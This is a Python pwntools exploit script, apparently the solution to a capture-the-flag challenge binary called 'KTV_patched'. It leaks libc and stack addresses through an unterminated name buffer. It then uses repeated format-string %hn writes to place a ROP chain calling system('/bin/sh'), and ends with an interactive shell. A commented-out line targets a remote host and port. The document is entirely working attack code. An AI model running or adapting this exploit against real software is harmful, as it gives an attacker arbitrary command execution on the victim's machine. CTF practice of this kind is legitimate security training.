from pwn import *

e = ELF('./KTV_patched')
libc = ELF('./libc.so.6')

p = process('./KTV_patched')
# p = remote('62.171.183.36', 30015)

p.sendlineafter(b'Enter your choice: ', b'1')
p.sendafter(b'Enter your name: ', b'A' * 0x28)
p.recvuntil(b'A' * 0x28)

leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x8ea5a
log.success(f'Libc Base : {hex(libc.address)}')

p.sendlineafter(b'Enter your choice: ', b'1')
p.sendafter(b'Enter your name: ', b'A' * 0x30)
p.recvuntil(b'A' * 0x30)

leak_stack = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Stack : {hex(leak_stack)}')

rip = leak_stack + 0x28

binsh = next(libc.search(b"/bin/sh\x00"))
system = libc.symbols['system']
pop_rdi = libc.address + 0x11b9ba
ret = libc.address + 0x289fe

def write_gadget(gadget, address):
    gadget_1 = gadget & 0xFFFF
    gadget_2 = ( gadget >> 16 ) & 0xFFFF
    gadget_3 = ( gadget >> 32 ) & 0xFFFF

    payload = b'A' * 10
    payload += f"%{gadget_1 - 20}c%12$hn".encode()
    payload = payload.ljust(0x20, b'\x00')
    payload += p64(address)

    p.sendlineafter(b'Enter your choice: ', b'2')
    p.sendlineafter(b'Please type your song lyrics: ', payload)

    p.sendlineafter(b'Please type your song lyrics: ', b'B')

    payload = b'A' * 10
    payload += f"%{gadget_2 - 20}c%12$hn".encode()
    payload = payload.ljust(0x20, b'\x00')
    payload += p64(address + 2)

    p.sendlineafter(b'Enter your choice: ', b'2')
    p.sendlineafter(b'Please type your song lyrics: ', payload)

    p.sendlineafter(b'Please type your song lyrics: ', b'B')

    payload = b'A' * 10
    payload += f"%{gadget_3 - 20}c%12$hn".encode()
    payload = payload.ljust(0x20, b'\x00')
    payload += p64(address + 4)

    p.sendlineafter(b'Enter your choice: ', b'2')
    p.sendlineafter(b'Please type your song lyrics: ', payload)

    p.sendlineafter(b'Please type your song lyrics: ', b'B')

write_gadget(pop_rdi, rip)
write_gadget(binsh, rip + 8)
write_gadget(ret, rip + 16)
write_gadget(system, rip + 24)

# p.sendlineafter(b'Enter your choice: ', b'3')

p.interactive()